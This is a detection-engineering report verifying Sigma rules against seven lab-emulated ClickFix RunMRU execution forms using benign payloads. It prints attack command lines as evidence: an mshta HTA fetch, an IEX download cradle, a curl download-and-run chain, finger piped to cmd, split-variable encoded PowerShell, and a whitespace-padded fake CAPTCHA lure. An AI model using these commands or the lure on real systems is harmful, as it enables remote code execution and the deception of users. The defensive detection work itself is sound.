# Verification scenarios: clickfix-runmru-execution

## Scope

Using `NETWORK.md` as the authoritative topology, the verified victim was
**win10inv** (VM 120, Windows 10 build 19045) at `192.168.1.70` on the target
network `192.168.1.0/24`. The benign payload host and callback sink was
**kali** at `192.168.4.50`, using TCP 8080 for Forms A–C and TCP 79 for Form E.
The `10.9.0.0/24` management network was control-plane context only and was
never an attack destination.

No traffic attributable to the declared attack tools
(mshta/powershell/cmd/curl/finger) left the lab — they contacted only
192.168.4.50 (ports 8080/79); the only off-lab traffic was OS telemetry
(svchost.exe to public DNS resolvers), recorded in the check-lab-scope.py
manifest via EID3 attribution (no NSM in .21).

The 300-event normalized export merges the original A-E run with the F-G
follow-on run. It contains seven declared-tool EID 3 connections to port 8080
and the Form-E connection to port 79. Port-79 record 44738 has PID 5148 and
event time `15:08:35.955Z`, matching the finger process in record 44481, though
Sysmon emitted `<unknown process>` in the network event's Image field. The
off-lab svchost attribution comes from the separate post-run safety manifest,
not from this normalized export. No packet, Zeek, Suricata, HTTP-header, or
network User-Agent evidence is claimed.

Forms F and G used only local `Set-Content` marker actions and produced no EID
3 network events. They add nothing off-lab.
`evidence/safety/check-lab-scope-fg.json` reports PASS with zero EID 3 or EID
22 events in the 07:29 follow-on window, and
`evidence/safety/manual-network-scope-fg.txt` records that a full `wevtutil`
export returned zero. The A-E scope record notes that the stage2
`Resolve-DnsName clickfix-stage3.lab` step reached a public resolver through
OS `svchost.exe`; this is recorded, not judged. Use a lab resolver or remove
that lookup in future runs.

Seven of ten grounded, lab-runnable Windows forms are now verified: 7/10 =
0.70, above the 0.60 coverage floor. The verification establishes execution
after a modeled ClickFix paste; it does not detect the lure page,
social-engineering text, clipboard operation, or human interaction itself.

## Run method and provenance

The original A-E run window was `2026-12-10T15:08:03Z` through
`2026-12-10T15:08:43Z`. The merged F-G follow-on window was
`2026-12-11T07:29:18Z` through `2026-12-11T07:29:31Z`. The Proxmox guest agent
started `C:\lab\victim-run-iter3.ps1` for A-E and
`C:\lab\victim-run-FG.ps1` for F-G through PowerShell as
`NT AUTHORITY\SYSTEM`. For each form the relevant script wrote a modeled
command to `HKU\.DEFAULT\...\Explorer\RunMRU`, updated `MRUList`, and launched
the corresponding executable.

Every top process is therefore parented by the guest-agent PowerShell trigger,
not `explorer.exe`. The EID 13 values independently establish the modeled
RunMRU artifact, but this noninteractive execution does not prove that a human
pasted a command or pressed Enter.

## Seven verified flows

| Form | RunMRU evidence | Process, file, and network evidence | ATT&CK mapping |
| --- | --- | --- | --- |
| **A — remote HTA** | Record 42803: `mshta http://192.168.4.50:8080/verify.hta\1` | Records 42815/42914/42925 show `mshta -> cmd -> PowerShell`; record 42914 contains `set x=pow`, `set y=ershell`, `call %x%%y%`, and `EncodedCommand`. EID 3 records 43749/43750/43755 reached kali:8080. EID 11 records 42909/43108/43249 show the cached HTA and markers. | T1204.002; T1218.005; T1059.001 |
| **B — PowerShell IEX download cradle** | Record 43779: `powershell ... IEX (New-Object Net.WebClient).DownloadString('http://192.168.4.50:8080/cradle')\1` | Record 43781 is the cradle process. EID 3 records 44050/44051 reached kali:8080; EID 4104 records 851/853 expose the cradle and benign returned stage; EID 11 record 44039 is marker B. | T1204.002; T1059.001 |
| **C — cmd curl downloader** | Record 44080: `cmd /c curl.exe ... -o %TEMP%\c.ps1 & powershell.exe ... -File %TEMP%\c.ps1\1` (Sysmon doubles `%` in Details) | Records 44082/44084/44087 show `cmd -> curl` and `cmd -> PowerShell`. EID 3 records 44408/44409 reached kali:8080. EID 11 records 44085/44264 show `c.ps1` and marker C; EID 4104 record 866 shows the benign script. | T1204.002; T1059.001; T1105 |
| **D — inline mshta vbscript** | Record 44440: `mshta vbscript:Execute(...CreateTextFile...)\1` | Record 44442 is a single mshta process; EID 11 record 44453 attributes marker D to it. No child interpreter or network event was observed for its ProcessGuid. | T1204.002; T1218.005 |
| **E — finger-protocol downloader** | Record 44471: `finger lab@192.168.4.50 \| cmd\1` | Records 44473/44481/44482/44489 show `cmd -> finger` plus the pipe's `cmd -> PowerShell` execution path. EID 3 record 44738 is the PID-correlated TCP connection to `192.168.4.50:79`; `evidence/kali-finger.log` records the request. EID 4104 record 882 and EID 11 record 44668 show the delivered benign marker action. | T1204.002; T1059.001; T1105 |
| **F — whitespace / `#` lure padding** | Record 48010: `powershell ... Set-Content clickfix-marker-F ...` followed by about 120 spaces and `# verify you are human - do not close this window - captcha token 7f3a\1` | EID 1 record 48022 is the local PowerShell marker process and EID 11 record 48275 is `clickfix-marker-F.txt`. The padding hides the real command from the victim's visible Run-box area. No EID 3 network event occurred. | T1204.002; T1059.001; T1027.010 |
| **G — bare interpreter / LOLBIN-only paste** | Record 53135: `powershell -NoProfile -Command "Set-Content ... clickfix-marker-G.txt ..."\1`; it contains a bare `powershell` token and none of the alert-tier constructs (`http`, IEX, `-enc`, mshta-vbscript, finger, and similar). | EID 1 record 53137 is the local PowerShell marker process and EID 11 record 53318 is `clickfix-marker-G.txt`. No EID 3 network event occurred. This value matches the broad HUNT tier and does not match the precise alert tier. | T1204.002; T1059.001 |

The benign payload references are `evidence/payloads/verify.hta`,
`evidence/payloads/server.py`, and `evidence/payloads/stage1-decoded.ps1`;
`evidence/payloads/SHA256SUMS.txt` is their safety hash manifest. All four
files are committed, and the manifest's SHA-256 values verify against the
three payloads.

## Rule coverage and precision

- `registry_set_clickfix_runmru_download.yml` is the precise alert tier and
  matches Forms A-F: records 42803, 43779, 44080, 44440, and 44471 match the
  strong command constructs (A via `http://`, B via `IEX`/`http://`, C via
  `http://`, D via `mshta vbscript:`, and E via `finger`/pipe-to-cmd), while
  Form F record 48010 matches the new lure-keyword branch. The alert retains
  `DavWWWRoot` WebDAV coverage but no longer treats bare UNC, `wget`, `curl`,
  or ` -o ` substrings as high-confidence constructs.
- `registry_set_runmru_interpreter_or_lolbin.yml` is the broad hunt tier. It
  matches bare interpreter or LOLBIN values such as `powershell.exe\1`, `pwsh`,
  `cmd`, `wscript`, `cscript`, `rundll32`, `regsvr32`, `schtasks`, `msiexec`,
  and `%comspec%`, plus loose UNC/download indicators moved out of the alert
  tier. Form F record 48010 and Form G record 53135 both match through their
  bare `powershell` tokens. Form F intentionally overlaps the alert tier; Form
  G does not match the alert tier because it contains no command or lure
  construct from that rule.
- `proc_creation_mshta_spawns_shell.yml` matches only Form A, record 42914.
  Form D is a measured blind spot because its inline scriptlet stays inside
  mshta and spawns no child. SigmaHQ already ships equivalent mshta child
  coverage; this local medium-level rule is a portable complementary hunt, not
  a novelty claim.
- `proc_creation_runmru_split_var_encoded_powershell.yml` matches only Form A,
  record 42914. Its `set ` + `call %` + `EncodedCommand` conjunction now accepts
  arbitrary variable names. It detects the cmd.exe runtime-assembly layer,
  where the interpreter name is absent and built from environment-variable
  fragments before `-EncodedCommand` is passed.
- `proc_creation_cmd_child_http_download_to_file.yml` matches only Form C,
  record 44084. It does not match Form E: finger uses port 79, has no HTTP(S)
  URL or file-output switch, and pipes commands to cmd rather than writing the
  transfer to a file.

All five rules are experimental and keep `fp_likelihood`, `precision_notes`,
`recommended_role`, and `level` together. The precise RunMRU rule has medium
provisional FP likelihood and remains a level-high alert; the clean corpus
contains only about three human RunMRU values. The broad RunMRU rule is a
high-FP, level-low hunt; the three supporting rules are level-medium hunts.

## Upstream overlap and distinct contribution

SigmaHQ's `registry_set_runmru_command_execution.yml` (`f9d091f6`) is a broad,
level-low RunMRU hunt that catches all seven verified forms. Its level-high
`registry_set_potential_clickfix_execution.yml` (`f5fe36cf`) requires RunMRU,
a URL, and a lure or tool; `registry_set_runmru_susp_command_execution.yml`
(`a7df0e9e`) requires RunMRU, PowerShell or pwsh, and a suspicious argument.
The latter two structurally miss the no-URL Form D (inline mshta scriptlet) and
Form E (finger piped to cmd).

Form F is the first `#`-padding positive sample in this lab; neither the clean
nor prior positive corpus contained one. It supplies the missing gradeable
positive for upstream padding rules
`registry_set_susp_runmru_space_character.yml` (`7a1b4c5e`),
`proc_creation_win_susp_clickfix_filefix_whitespace_padding.yml` (`3ae9974a`),
and `proc_creation_win_susp_clickfix_filefix_execution.yml` (`d487ed4a`, which
hard-requires `#`). The disposition is **upstream, adopt-and-measure**. This
repository does not yet ship a dedicated padding rule; that is a future
enhancement, not part of this iteration.

This verification's RunMRU contribution is a precision-measured ALERT tier for
the no-URL RunMRU forms (inline mshta scriptlet, finger) that upstream's
level-high ClickFix registry rules miss, plus a specific lure branch. The
loose bare-UNC, `wget`, `curl`, and ` -o ` indicators were moved to the broad
hunt tier. The other distinct contribution is the runtime-assembly rule,
which sees the split-variable cmd.exe layer.

SigmaHQ's `proc_creation_win_powershell_encode.yml` fires on the child
PowerShell `-EncodedCommand`, not on the cmd.exe command where the obfuscation
lives. The local split-variable rule therefore covers a genuinely uncovered
defense-evasion layer. The local mshta-child rule, by contrast, is explicitly
an equivalent portable complement to existing SigmaHQ coverage.

## Open scenario gaps

These are the three remaining **OPEN** forms among the ten grounded,
lab-runnable Windows scenarios. They are not LAB-CAPABILITY exclusions:

- **Genuine interactive Explorer-parented paste — OPEN, highest priority.**
  Not yet verified. win10inv currently has no interactive console user, and
  these runs used the guest agent as SYSTEM. Consequently every top process is
  guest-agent-parented and RunMRU lands in `HKU\.DEFAULT`, not
  `HKU\<SID>\...`. Verification requires an interactive console paste that
  yields `explorer.exe` parentage and a user-SID RunMRU value.
- **WebDAV/UNC mount from the Run dialog — OPEN.** No WebDAV service was stood
  up in these runs; this was a skipped step, not a missing lab
  capability. The precise alert tier retains `DavWWWRoot`; bare UNC is now a
  hunt-tier indicator. Neither path has been lab-verified.
- **FileFix / address-bar paste — OPEN.** This GUI form produces no RunMRU
  artifact, so both RunMRU tiers are structurally blind. It needs the
  alternative `explorer.exe`-parent provenance signal. SigmaHQ ships FileFix
  rules that the lab can now grade in part with Form F's padding positive.

macOS ClickFix and Linux ClickFix remain **LAB-CAPABILITY** exclusions: there
is no macOS host and no `linux_verify_baseline`. See
[lab-capabilities.md](../../../../playbooks/lab-capabilities.md). The lack of
NSM is also a documented sensor limitation, but it is not used to relabel the
three runnable Windows gaps.
